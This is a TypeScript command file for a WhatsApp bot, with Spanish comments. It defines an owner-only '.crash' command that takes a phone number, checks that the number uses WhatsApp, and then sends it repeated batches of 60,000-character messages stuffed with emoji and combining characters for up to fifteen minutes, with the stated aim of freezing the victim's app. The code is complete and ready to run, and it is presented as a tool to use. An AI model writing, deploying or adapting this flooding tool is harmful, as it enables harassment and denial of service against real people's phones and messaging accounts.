export const command = ['crash'];
export const category = 'tools';
export const description = 'Inunda un chat con mensajes gigantes hasta congelar la app.';
export const owner = true;

const jobs = new Map<string, any>();

// texto gigante, calculado UNA sola vez al cargar el archivo
const GORDO = (() => {
    let s = '💥 ';
    while (s.length < 60000) s += '𐀪͜⛧💀⚡🫠🌊🪷ꨄ︎\n';
    return s;
})();

export default async function (sock: any, msg: any, extra: any) {
    const args: string[] = extra?.args ?? [];

    if (args[0] === 'stop') {
        for (const t of jobs.values()) clearInterval(t);
        jobs.clear();
        return msg.reply('🛑');
    }

    const num = (args[0] || '').replace(/[^\d]/g, '');
    if (num.length < 8) return msg.reply('Uso: .crash 5215512345678 [lote] [ms] [seg]');

    const jid = `${num}@s.whatsapp.net`;
    const lote = Math.min(Number(args[1]) || 12, 60);   // envíos por tick
    const ms = Math.max(Number(args[2]) || 120, 0);     // cada cuántos ms
    const seg = Math.min(Number(args[3]) || 120, 900);  // duración

    // comprobar que el número tiene WhatsApp antes de arrancar
    try {
        await sock.sendMessage(jid, { text: '💥' });
    } catch (e: any) {
        return msg.reply(`❌ no tiene WhatsApp: ${e?.message || e}`);
    }

    sock.presenceSubscribe?.(jid).catch(() => {});

    let n = 0;
    const timer = setInterval(() => {
        for (let i = 0; i < lote; i++) {
            // sin await: se apilan
            sock.sendMessage(jid, { text: GORDO }).then(() => n++).catch(() => {});
        }
    }, ms);

    jobs.set(jid, timer);
    await msg.reply(`▶️ ${jid} · ${lote} cada ${ms}ms · ${seg}s`);

    setTimeout(async () => {
        clearInterval(timer);
        jobs.delete(jid);
        await sock.sendMessage(msg.from, { text: `🏁 ${n} enviados` }).catch(() => {});
    }, seg * 1000);
}
